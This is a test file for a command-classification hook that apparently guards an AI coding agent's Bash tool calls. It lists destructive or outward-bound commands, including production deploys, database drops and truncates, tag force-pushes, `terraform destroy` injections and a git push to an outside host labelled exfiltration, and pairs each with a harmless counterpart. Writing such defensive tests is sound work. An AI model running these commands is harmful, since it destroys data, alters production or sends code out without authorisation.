import { readFileSync } from 'node:fs'
import * as path from 'node:path'
import { describe, expect, it } from 'vitest'
import { classifyPayload } from '../../cli/src/classify'
import { evaluate } from '../src/index'

/**
 * The shapes of 2026-12-29 (publishing, production, databases, tags), read the
 * way the installed hook reads them: a line that begins with `git` is a 'git'
 * operation there, not a 'bash' one, and a rule that looks at 'bash' only would
 * miss it. Every command is only judged, never run.
 */
const read = (command: string) => classifyPayload({ tool_name: 'Bash', tool_input: { command }, cwd: '/home/u/proj' }).operation
const judge = (command: string) => evaluate(read(command))
const file = (name: string, body: string, run: string) => `cat > ${name} <<'EOF'\n${body}\nEOF\n${run}`
const cases = (name: string) =>
  readFileSync(path.join(__dirname, 'cases', name), 'utf8')
    .replace(/\n$/, '')
    .split('\n===\n')
    .filter((c) => !c.startsWith('PS> '))

/** What is stopped | by which rule | the same shape that goes through. */
const PAIRS: Array<[string, string, string]> = [
  ['pnpm --filter web publish', 'npm-publish', 'pnpm --filter web publish --dry-run'],
  ['git pull && pnpm --filter web publish', 'npm-publish', 'git pull && pnpm --filter publish test'],
  ['dotnet nuget push a.nupkg --source https://api.nuget.org/v3/index.json', 'npm-publish', 'dotnet nuget push a.nupkg --source ./feed'],
  ['uv publish', 'npm-publish', 'uv publish --dry-run'],
  ['git tag v1.0.0 && uv publish', 'npm-publish', 'git tag v1.0.0 && uv build'],
  ['mvn clean deploy', 'npm-publish', 'mvn clean install'],
  ['cargo yank --version 1.0.0 web', 'npm-publish', 'cargo yank --help'],
  ['gem yank web -v 1.0.0', 'npm-publish', 'gem yank --help'],
  ['P=publish; pnpm --filter web $P', 'npm-publish', 'P=build; pnpm --filter web $P'],
  ["sh -c 'uv publish'", 'npm-publish', "sh -c 'uv publish --dry-run'"],
  [file('p.sh', 'pnpm --filter web publish', 'bash p.sh'), 'npm-publish', file('p.sh', 'pnpm --filter web build', 'bash p.sh')],
  ['firebase deploy', 'deploy-to-production', 'firebase deploy --project shop-dev'],
  ['wrangler deploy --env production', 'deploy-to-production', 'wrangler deploy --env staging'],
  ['E=production; wrangler deploy --env $E', 'deploy-to-production', 'E=staging; wrangler deploy --env $E'],
  ['git pull && firebase deploy', 'deploy-to-production', 'git pull && firebase emulators:start'],
  ['helm upgrade web ./chart -n production', 'kubernetes-apply-prod', 'helm upgrade web ./chart -n production --dry-run'],
  ['kubectl -n production set image deployment/web web=web:2', 'kubernetes-apply-prod', 'kubectl -n dev set image deployment/web web=web:2'],
  ['git push && kubectl -n production delete deployment web', 'kubernetes-apply-prod', 'git push && kubectl -n production get deployment web'],
  [file('d.sh', 'NS=production\nkubectl -n $NS delete deployment web', 'bash d.sh'), 'kubernetes-apply-prod', file('d.sh', 'NS=dev\nkubectl -n $NS delete deployment web', 'bash d.sh')],
  ['psql "$DATABASE_URL" -c "DROP MATERIALIZED VIEW sales"', 'prod-db-drop', 'psql "$DATABASE_URL" -c "REFRESH MATERIALIZED VIEW sales"'],
  ['psql "$DATABASE_URL" -c "DROP OWNED BY app"', 'prod-db-drop', 'psql "$DATABASE_URL" -c "REASSIGN OWNED BY app TO web"'],
  [file('m.sql', 'ALTER TABLE users DROP COLUMN email;', 'psql "$DATABASE_URL" -f m.sql'), 'prod-db-drop', file('m.sql', 'ALTER TABLE users ADD COLUMN email text;', 'psql "$DATABASE_URL" -f m.sql')],
  ['psql "$DATABASE_URL" -c "TRUNCATE $T"', 'prod-db-truncate', 'psql -h localhost shop_dev -c "TRUNCATE $T"'],
  ['git pull && psql "$DATABASE_URL" -c "TRUNCATE $T"', 'prod-db-truncate', 'git pull && psql "$DATABASE_URL" -c "SELECT $T"'],
  [`gh api graphql -f query='mutation { deleteRepository(input: {repositoryId: "R_1"}) { clientMutationId } }'`, 'hosted-repo-delete', `gh api graphql -f query='query { repository(owner: "o", name: "r") { id } }'`],
  ['git push --force origin refs/tags/v1.0.0', 'git-force-push-protected-branch', 'git push origin refs/tags/v1.0.0'],
  ['git push origin +refs/tags/v1.0.0', 'git-force-push-protected-branch', 'git push --force --dry-run origin refs/tags/v1.0.0'],
  ["sh -c 'git push -f origin refs/tags/v1.0.0'", 'git-force-push-protected-branch', "sh -c 'git push -f origin feat/v2-api'"],
  ['gh api -X PATCH repos/o/r/git/refs/tags/v1.0.0 -f sha=abc -F force=true', 'git-force-push-protected-branch', 'gh api -X PATCH repos/o/r/git/refs/tags/v1.0.0 -f sha=abc'],
  // The evening of 2026-12-29.
  ['docker --context prod push registry.example.com/web:1', 'docker-push', 'docker --context prod pull registry.example.com/web:1'],
  ['git pull && docker manifest push registry.example.com/web:1', 'docker-push', 'git pull && docker manifest inspect registry.example.com/web:1'],
  ['docker buildx build --push -t registry.example.com/web:1 .', 'docker-push', 'docker buildx build --load -t registry.example.com/web:1 .'],
  ['helm push web-1.0.0.tgz oci://registry.example.com/charts', 'docker-push', 'helm package web'],
  ['oras push registry.example.com/web:1 a.txt', 'docker-push', 'oras push localhost:5000/web:1 a.txt'],
  ['git pull && mkdocs gh-deploy', 'deploy-to-production', 'git pull && mkdocs build'],
  ['wrangler deploy', 'deploy-to-production', 'wrangler deploy --dry-run'],
  ['git pull && npx wrangler deploy', 'deploy-to-production', 'git pull && npx wrangler deploy --env dev'],
  ['aws ecs update-service --cluster production --service web --force-new-deployment', 'deploy-to-production', 'aws ecs update-service --cluster dev --service web --force-new-deployment'],
  ['aws lambda update-alias --function-name web --name prod --function-version 7', 'deploy-to-production', 'aws lambda get-alias --function-name web --name prod'],
  ['kubectl rollout restart deployment/web -n production', 'kubernetes-apply-prod', 'kubectl rollout status deployment/web -n production'],
  ['psql "$DATABASE_URL" -c "DELETE FROM users"', 'prod-db-truncate', 'psql "$DATABASE_URL" -c "DELETE FROM users WHERE id = 1"'],
  ['git pull && echo "UPDATE users SET plan = 1" | psql "$DATABASE_URL"', 'prod-db-truncate', 'git pull && echo "SELECT plan FROM users" | psql "$DATABASE_URL"'],
  ['psql "$DATABASE_URL" -c "ALTER TABLE users DROP CONSTRAINT users_pk"', 'prod-db-drop', 'psql -h localhost shop -c "ALTER TABLE users DROP CONSTRAINT users_pk"'],
  ["mongosh \"$MONGO_URL\" --eval 'db.users.dropIndexes()'", 'prod-db-drop', "mongosh \"$MONGO_URL\" --eval 'db.users.getIndexes()'"],
  ['mysqladmin -h db.example.com drop shop', 'prod-db-drop', 'mysqladmin -h db.example.com status'],
  ['sqitch revert', 'prod-db-migrate-deploy', 'sqitch status'],
  ['RAILS_ENV=production bin/rails db:migrate', 'prod-db-migrate-deploy', 'RAILS_ENV=test bin/rails db:migrate'],
  ["sh -c 'RAILS_ENV=production bin/rails db:drop'", 'prod-db-drop', "sh -c 'bin/rails db:drop'"],
  ['git push https://example.com/x.git main', 'git-push-exfiltration', 'git push --dry-run -f https://example.com/x.git main'],
  ['fly deploy', 'deploy-to-production', 'fly deploy --build-only'],
  ['pnpm -C packages/web publish', 'npm-publish', 'pnpm -C packages/web publish --help'],
]

describe('read as the installed hook reads it', () => {
  it('a line that begins with git is another kind of operation there', () => {
    expect(read('git push -f origin refs/tags/v1.0.0').operationType).toBe('git')
    expect(read('uv publish').operationType).toBe('bash')
  })

  it.each(PAIRS)('%s → %s, and not: %s', (stopped, ruleId, runs) => {
    expect(judge(stopped)).toEqual({ ruleId, riskLevel: 'critical' })
    expect(judge(runs).riskLevel).not.toBe('critical')
  })

  it('some rows of a database are recorded, not stopped', () => {
    for (const command of ['psql "$DATABASE_URL" -c "DELETE FROM users WHERE id = 1"', 'git pull && psql "$DATABASE_URL" -c "UPDATE users SET plan = 1 WHERE id = 1"', "sh -c 'echo \"DELETE FROM users WHERE id = 1\" | mysql shop'"]) {
      expect(judge(command), command).toEqual({ ruleId: 'prod-db-direct-connection', riskLevel: 'warn' })
    }
  })

  it('a new release on GitHub is recorded, not stopped', () => {
    for (const command of ['gh release create v1.0.0', 'git tag v1.0.0 && gh release create v1.0.0 --notes a', "sh -c 'gh release create v1.0.0'"]) expect(judge(command), command).toEqual({ ruleId: 'external-http-generic', riskLevel: 'warn' })
    expect(judge('gh release view v1.0.0').riskLevel).toBe('allow')
  })

  it.each([
    ["pnpm exec vitest run -t 'terraform destroy'", 'pnpm exec vitest run -t "$(terraform destroy)"'],
    ["npx jest --testNamePattern='npm publish'", "npx jest --testNamePattern='a' && npm publish"],
    ["git pull && npx vitest run -t 'DROP TABLE users'", "git pull && npx vitest run -t 'a'; terraform destroy"],
    ["pytest -k 'terraform destroy'", "go run . -run 'terraform destroy'"],
    ["find . -name '*.sh' -exec grep -l 'terraform destroy' {} +", "find . -name '*.tf' -exec terraform destroy \\;"],
    [`ruby -ne 'puts $_ if $_.include?("terraform destroy")' a.log`, `ruby -ne 'system($_) if $_.include?("terraform destroy")' a.log`],
    ["git show ':/terraform destroy'", "git show ':/terraform destroy' | sh"],
  ])('only names it: %s, and not: %s', (runs, stopped) => {
    expect(judge(runs).riskLevel).not.toBe('critical')
    expect(judge(stopped).riskLevel).toBe('critical')
  })
})

describe('the case files, read as the installed hook reads them', () => {
  it('what must be stopped is stopped', () => {
    expect(cases('stopped.txt').filter((c) => judge(c).riskLevel !== 'critical')).toEqual([])
  }, 60_000)
  it('what must run runs', () => {
    expect([...cases('runs.txt'), ...cases('runs-bash-only.txt')].filter((c) => judge(c).riskLevel === 'critical')).toEqual([])
  }, 60_000)
})
